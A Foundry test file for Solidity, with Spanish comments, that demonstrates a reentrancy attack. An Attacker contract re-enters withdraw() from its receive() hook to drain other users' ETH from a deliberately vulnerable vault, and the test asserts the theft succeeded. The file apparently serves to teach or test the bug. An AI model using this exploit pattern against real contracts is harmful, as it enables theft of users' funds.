// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test, console} from "forge-std/Test.sol";
import {VulnerableVault} from "../src/VulnerableVault.sol";

/// @notice Atacante: deposita 1 ETH y, en cada pago que recibe, vuelve a llamar a withdraw()
///         antes de que el vault ponga su saldo en cero.
contract Attacker {
    VulnerableVault public immutable vault;
    address public immutable owner;

    constructor(VulnerableVault _vault) {
        vault = _vault;
        owner = msg.sender;
    }

    function attack() external payable {
        vault.deposit{value: msg.value}();
        vault.withdraw();
    }

    receive() external payable {
        if (address(vault).balance >= vault.balances(address(this))) {
            vault.withdraw();
        }
    }
}

contract VulnerableVaultTest is Test {
    VulnerableVault vault;
    Attacker attacker;
    address alice = makeAddr("alice");
    address bob = makeAddr("bob");
    address mallory = makeAddr("mallory");

    function setUp() public {
        vault = new VulnerableVault();
        vm.deal(alice, 5 ether);
        vm.deal(bob, 5 ether);
        vm.prank(alice);
        vault.deposit{value: 5 ether}();
        vm.prank(bob);
        vault.deposit{value: 5 ether}();

        vm.prank(mallory);
        attacker = new Attacker(vault);
        vm.deal(mallory, 1 ether);
    }

    /// El atacante deposita 1 ETH y se lleva los 10 ETH de Alice y Bob.
    function test_ReentrancyAttackStealsFunds() public {
        vm.prank(mallory);
        attacker.attack{value: 1 ether}();

        console.log("Depositado por el atacante:", uint256(1 ether));
        console.log("Balance final del atacante:", address(attacker).balance);
        console.log("Balance final del vault:   ", address(vault).balance);

        assertGt(address(attacker).balance, 1 ether, "el atacante no robo nada");
        assertEq(address(vault).balance, 0);
    }

    function test_HonestWithdraw() public {
        vm.prank(alice);
        vault.withdraw();
        assertEq(alice.balance, 5 ether);
        assertEq(vault.balances(alice), 0);
    }
}
